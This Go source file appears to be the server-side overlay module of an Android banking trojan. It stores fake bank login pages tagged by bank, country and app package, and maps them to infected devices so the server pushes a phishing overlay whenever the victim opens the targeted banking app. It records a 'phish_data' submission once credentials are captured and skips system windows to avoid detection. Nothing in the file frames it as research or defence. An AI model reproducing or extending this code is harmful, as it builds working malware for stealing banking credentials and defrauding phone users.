package main

import (
	"crypto/rand"
	"encoding/hex"
	"encoding/json"
	"errors"
	"os"
	"path/filepath"
	"sort"
	"strings"
	"sync"
	"time"
)

// Overlay templates and per-device app→template mappings.
//
// A mapping is what makes an injection survive a panel reload, a server
// restart and a second operator: the server itself starts the overlay when the
// device reports the mapped package in the foreground. Templates are stored as
// individual HTML files; mappings only reference them.

const (
	overlayModeOnce   = "once"
	overlayModeAlways = "always"

	overlayTemplatesDir = "data/overlay_templates"
	overlayIndexFile    = "data/overlay_templates/index.json"
	overlayMappingsFile = "data/overlays.json"

	overlayMaxHTML      = 12 << 20 // 12 MB: one WS frame with a 10 s deadline
	overlayMaxTemplates = 300
	// Two window events for the same app arrive within a second; do not
	// restart the overlay while it is still opening.
	overlayCooldown = 3 * time.Second
)

var errOverlayNotFound = errors.New("overlay não encontrado")

type OverlayTemplate struct {
	ID        string    `json:"id"`
	Name      string    `json:"name"`
	Bank      string    `json:"bank,omitempty"`
	Country   string    `json:"country,omitempty"`
	Package   string    `json:"package,omitempty"`
	Size      int       `json:"size"`
	UpdatedAt time.Time `json:"updated_at"`
}

type OverlayMapping struct {
	ID          string    `json:"id"`
	UID         string    `json:"uid"`
	Package     string    `json:"pkg"`
	TemplateID  string    `json:"template_id"`
	Mode        string    `json:"mode"`
	Enabled     bool      `json:"enabled"`
	SubmittedAt time.Time `json:"submitted_at,omitempty"`
	LastShownAt time.Time `json:"last_shown_at,omitempty"`
	CreatedAt   time.Time `json:"created_at"`
}

type OverlayStore struct {
	mu       sync.Mutex
	baseDir  string
	entries  map[string]*OverlayTemplate
	mappings []*OverlayMapping
}

func NewOverlayStore(baseDir string) *OverlayStore {
	s := &OverlayStore{baseDir: baseDir, entries: map[string]*OverlayTemplate{}}
	s.load()
	return s
}

func (s *OverlayStore) dir() string {
	return filepath.Join(s.baseDir, overlayTemplatesDir)
}

func (s *OverlayStore) load() {
	_ = os.MkdirAll(s.dir(), 0o755)
	if data, err := os.ReadFile(filepath.Join(s.baseDir, overlayIndexFile)); err == nil {
		var list []*OverlayTemplate
		if json.Unmarshal(data, &list) == nil {
			for _, t := range list {
				if t != nil && t.ID != "" {
					s.entries[t.ID] = t
				}
			}
		}
	}
	if data, err := os.ReadFile(filepath.Join(s.baseDir, overlayMappingsFile)); err == nil {
		var list []*OverlayMapping
		if json.Unmarshal(data, &list) == nil {
			for _, m := range list {
				if m != nil && m.ID != "" && m.UID != "" {
					s.mappings = append(s.mappings, m)
				}
			}
		}
	}
}

func randomOverlayID() string {
	buf := make([]byte, 8)
	if _, err := rand.Read(buf); err != nil {
		return time.Now().Format("150405.000000")
	}
	return hex.EncodeToString(buf)
}

func writeFileAtomic(path string, data []byte, mode os.FileMode) error {
	tmp := path + ".tmp"
	if err := os.WriteFile(tmp, data, mode); err != nil {
		return err
	}
	return os.Rename(tmp, path)
}

// persistTemplatesLocked writes the index; s.mu must be held.
func (s *OverlayStore) persistTemplatesLocked() {
	list := make([]*OverlayTemplate, 0, len(s.entries))
	for _, t := range s.entries {
		list = append(list, t)
	}
	sort.Slice(list, func(i, j int) bool { return list[i].UpdatedAt.After(list[j].UpdatedAt) })
	data, _ := json.MarshalIndent(list, "", "  ")
	_ = writeFileAtomic(filepath.Join(s.baseDir, overlayIndexFile), data, 0o644)
}

// persistMappingsLocked writes the mapping list; s.mu must be held.
func (s *OverlayStore) persistMappingsLocked() {
	data, _ := json.MarshalIndent(s.mappings, "", "  ")
	_ = writeFileAtomic(filepath.Join(s.baseDir, overlayMappingsFile), data, 0o644)
}

func (s *OverlayStore) ListTemplates() []*OverlayTemplate {
	s.mu.Lock()
	defer s.mu.Unlock()
	out := make([]*OverlayTemplate, 0, len(s.entries))
	for _, t := range s.entries {
		out = append(out, t)
	}
	sort.Slice(out, func(i, j int) bool { return out[i].UpdatedAt.After(out[j].UpdatedAt) })
	return out
}

func (s *OverlayStore) GetTemplate(id string) (*OverlayTemplate, string, error) {
	s.mu.Lock()
	t, ok := s.entries[id]
	s.mu.Unlock()
	if !ok {
		return nil, "", errOverlayNotFound
	}
	data, err := os.ReadFile(filepath.Join(s.dir(), id+".html"))
	if err != nil {
		return nil, "", errOverlayNotFound
	}
	return t, string(data), nil
}

func (s *OverlayStore) SaveTemplate(name, bank, country, pkg, html string) (*OverlayTemplate, error) {
	name = strings.TrimSpace(name)
	if name == "" {
		name = "Template " + time.Now().Format("02/01 15:04")
	}
	if len(name) > 100 {
		name = name[:100]
	}
	if strings.TrimSpace(html) == "" {
		return nil, errors.New("HTML vazio")
	}
	if len(html) > overlayMaxHTML {
		return nil, errors.New("template acima de 12 MB")
	}
	s.mu.Lock()
	defer s.mu.Unlock()
	if len(s.entries) >= overlayMaxTemplates {
		return nil, errors.New("limite de templates atingido")
	}
	t := &OverlayTemplate{
		ID:        randomOverlayID(),
		Name:      name,
		Bank:      sanitizeAuthStr(bank, 60),
		Country:   sanitizeAuthStr(country, 2),
		Package:   sanitizePackage(pkg),
		Size:      len(html),
		UpdatedAt: time.Now(),
	}
	if err := writeFileAtomic(filepath.Join(s.dir(), t.ID+".html"), []byte(html), 0o644); err != nil {
		return nil, err
	}
	s.entries[t.ID] = t
	s.persistTemplatesLocked()
	return t, nil
}

// UIDsForTemplate lists device UIDs with a mapping to this template.
func (s *OverlayStore) UIDsForTemplate(id string) []string {
	s.mu.Lock()
	defer s.mu.Unlock()
	seen := map[string]bool{}
	for _, m := range s.mappings {
		if m.TemplateID == id {
			seen[m.UID] = true
		}
	}
	out := make([]string, 0, len(seen))
	for uid := range seen {
		out = append(out, uid)
	}
	return out
}

// MappingsForTemplate returns copies of the mappings that reference a template.
func (s *OverlayStore) MappingsForTemplate(id string) []*OverlayMapping {
	s.mu.Lock()
	defer s.mu.Unlock()
	out := make([]*OverlayMapping, 0)
	for _, m := range s.mappings {
		if m.TemplateID == id {
			out = append(out, cloneMapping(m))
		}
	}
	return out
}

func (s *OverlayStore) DeleteTemplate(id string) error {
	s.mu.Lock()
	defer s.mu.Unlock()
	if _, ok := s.entries[id]; !ok {
		return errOverlayNotFound
	}
	delete(s.entries, id)
	_ = os.Remove(filepath.Join(s.dir(), id+".html"))
	// Disable mappings that referenced it; keep the row for visibility.
	for _, m := range s.mappings {
		if m.TemplateID == id {
			m.Enabled = false
		}
	}
	s.persistTemplatesLocked()
	s.persistMappingsLocked()
	return nil
}

func cloneMapping(m *OverlayMapping) *OverlayMapping {
	if m == nil {
		return nil
	}
	cp := *m
	return &cp
}

func (s *OverlayStore) ListMappings(uid string) []*OverlayMapping {
	s.mu.Lock()
	defer s.mu.Unlock()
	out := make([]*OverlayMapping, 0, len(s.mappings))
	for _, m := range s.mappings {
		if m.UID == uid {
			out = append(out, cloneMapping(m))
		}
	}
	sort.Slice(out, func(i, j int) bool { return out[i].CreatedAt.After(out[j].CreatedAt) })
	return out
}

// UpsertMappings creates one mapping per package, replacing an existing row for
// uid+pkg. It returns the current list for that device.
func (s *OverlayStore) UpsertMappings(uid string, pkgs []string, templateID, mode string) ([]*OverlayMapping, error) {
	if mode != overlayModeAlways {
		mode = overlayModeOnce
	}
	s.mu.Lock()
	defer s.mu.Unlock()
	if _, ok := s.entries[templateID]; !ok {
		return nil, errOverlayNotFound
	}
	seen := map[string]bool{}
	for _, raw := range pkgs {
		pkg := sanitizePackage(raw)
		if pkg == "" || seen[pkg] {
			continue
		}
		seen[pkg] = true
		var found *OverlayMapping
		for _, m := range s.mappings {
			if m.UID == uid && m.Package == pkg {
				found = m
				break
			}
		}
		if found != nil {
			found.TemplateID = templateID
			found.Mode = mode
			found.Enabled = true
			found.SubmittedAt = time.Time{}
			found.LastShownAt = time.Time{}
			continue
		}
		s.mappings = append(s.mappings, &OverlayMapping{
			ID:         randomOverlayID(),
			UID:        uid,
			Package:    pkg,
			TemplateID: templateID,
			Mode:       mode,
			Enabled:    true,
			CreatedAt:  time.Now(),
		})
	}
	s.persistMappingsLocked()
	return s.listMappingsLocked(uid), nil
}

func (s *OverlayStore) listMappingsLocked(uid string) []*OverlayMapping {
	out := make([]*OverlayMapping, 0, len(s.mappings))
	for _, m := range s.mappings {
		if m.UID == uid {
			out = append(out, cloneMapping(m))
		}
	}
	sort.Slice(out, func(i, j int) bool { return out[i].CreatedAt.After(out[j].CreatedAt) })
	return out
}

// UpdateMapping toggles enabled/mode and optionally clears the submitted mark.
func (s *OverlayStore) UpdateMapping(id string, enabled *bool, mode string, reset bool) (*OverlayMapping, error) {
	s.mu.Lock()
	defer s.mu.Unlock()
	for _, m := range s.mappings {
		if m.ID != id {
			continue
		}
		if enabled != nil {
			m.Enabled = *enabled
		}
		if mode == overlayModeAlways || mode == overlayModeOnce {
			m.Mode = mode
		}
		if reset {
			m.SubmittedAt = time.Time{}
			m.LastShownAt = time.Time{}
		}
		s.persistMappingsLocked()
		return cloneMapping(m), nil
	}
	return nil, errOverlayNotFound
}

func (s *OverlayStore) DeleteMapping(id string) (*OverlayMapping, error) {
	s.mu.Lock()
	defer s.mu.Unlock()
	for i, m := range s.mappings {
		if m.ID == id {
			s.mappings = append(s.mappings[:i], s.mappings[i+1:]...)
			s.persistMappingsLocked()
			return cloneMapping(m), nil
		}
	}
	return nil, errOverlayNotFound
}

func (s *OverlayStore) HasEnabled(uid string) bool {
	s.mu.Lock()
	defer s.mu.Unlock()
	for _, m := range s.mappings {
		if m.UID == uid && m.Enabled {
			return true
		}
	}
	return false
}

// EnabledFor reports whether pkg still has an enabled mapping.
func (s *OverlayStore) EnabledFor(uid, pkg string) bool {
	s.mu.Lock()
	defer s.mu.Unlock()
	for _, m := range s.mappings {
		if m.UID == uid && m.Package == pkg && m.Enabled {
			return true
		}
	}
	return false
}

// Find returns the HTML and mode when pkg should show an overlay now.
func (s *OverlayStore) Find(uid, pkg string) (string, string, bool) {
	if pkg == "" || overlayTransientPkg(pkg) {
		return "", "", false
	}
	s.mu.Lock()
	var match *OverlayMapping
	for _, m := range s.mappings {
		if m.UID == uid && m.Package == pkg && m.Enabled {
			match = m
			break
		}
	}
	if match == nil {
		s.mu.Unlock()
		return "", "", false
	}
	if match.Mode == overlayModeOnce && !match.SubmittedAt.IsZero() {
		s.mu.Unlock()
		return "", "", false
	}
	if time.Since(match.LastShownAt) < overlayCooldown {
		s.mu.Unlock()
		return "", "", false
	}
	// Copy before unlocking: another upsert may rewrite these fields.
	templateID, mode := match.TemplateID, match.Mode
	s.mu.Unlock()
	tpl, html, err := s.GetTemplate(templateID)
	if err != nil || tpl == nil || html == "" {
		return "", "", false
	}
	return html, mode, true
}

func (s *OverlayStore) MarkShown(uid, pkg string) {
	s.mu.Lock()
	defer s.mu.Unlock()
	for _, m := range s.mappings {
		if m.UID == uid && m.Package == pkg && m.Enabled {
			m.LastShownAt = time.Now()
			s.persistMappingsLocked()
			return
		}
	}
}

// MarkSubmitted is called from the device's phish_data event.
func (s *OverlayStore) MarkSubmitted(uid, pkg string) {
	s.mu.Lock()
	defer s.mu.Unlock()
	for _, m := range s.mappings {
		if m.UID == uid && m.Package == pkg {
			m.SubmittedAt = time.Now()
			s.persistMappingsLocked()
			return
		}
	}
}

// overlayTransientPkg mirrors the app-side ignore list for system windows that
// would otherwise start an overlay every time a keyboard or dialog opens.
func overlayTransientPkg(pkg string) bool {
	switch pkg {
	case "android", "com.android.systemui",
		"com.android.permissioncontroller", "com.google.android.permissioncontroller",
		"com.android.packageinstaller", "com.google.android.packageinstaller",
		"com.android.vpndialogs", "com.google.android.inputmethod.latin",
		"com.touchtype.swiftkey", "com.samsung.android.honeyboard",
		"ru.yandex.androidkeyboard", "com.baidu.input":
		return true
	}
	return strings.HasPrefix(pkg, "com.bytrat.")
}
